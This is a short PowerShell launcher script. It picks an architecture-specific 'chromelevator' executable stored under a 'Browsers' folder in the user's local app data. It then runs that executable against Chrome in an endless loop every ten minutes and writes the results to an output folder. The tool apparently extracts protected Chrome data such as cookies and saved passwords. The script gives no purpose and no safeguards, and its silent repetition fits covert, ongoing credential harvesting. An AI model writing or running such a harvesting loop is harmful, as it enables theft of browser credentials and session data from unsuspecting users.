$global:TargetDirectory = Join-Path $env:LOCALAPPDATA "Browsers"
$global:ModuleDirectory = Join-Path $global:TargetDirectory "Modules"
$global:ModuleCBI = Join-Path $global:ModuleDirectory "cbi"
$global:mcbi_x64 = Join-Path $global:ModuleCBI "chromelevator_x64.exe"
$global:mcbi_arm64 = Join-Path $global:ModuleCBI "chromelevator_arm64.exe"

$Architecture = [System.Runtime.InteropServices.RuntimeInformation]::OSArchitecture.ToString()
switch ($Architecture) {
    "Arm64" {
        $global:mcbi = $global:mcbi_arm64
    }
    "X64" {
        $global:mcbi = $global:mcbi_x64
    }
    default {
        throw "Unsupported system architecture: $Architecture"
    }
}

$outDir = Join-Path (Get-Location) "../../out/"
if (!(Test-Path -LiteralPath $outDir -PathType Container)) {
    New-Item -ItemType Directory -Path $outDir -Force | Out-Null
}

while ($true) {
    Start-Process -FilePath $global:mcbi -ArgumentList @(
        "-f", "chrome",
        "-o", "../../out/"
    ) 
    Start-Sleep -Seconds 600
}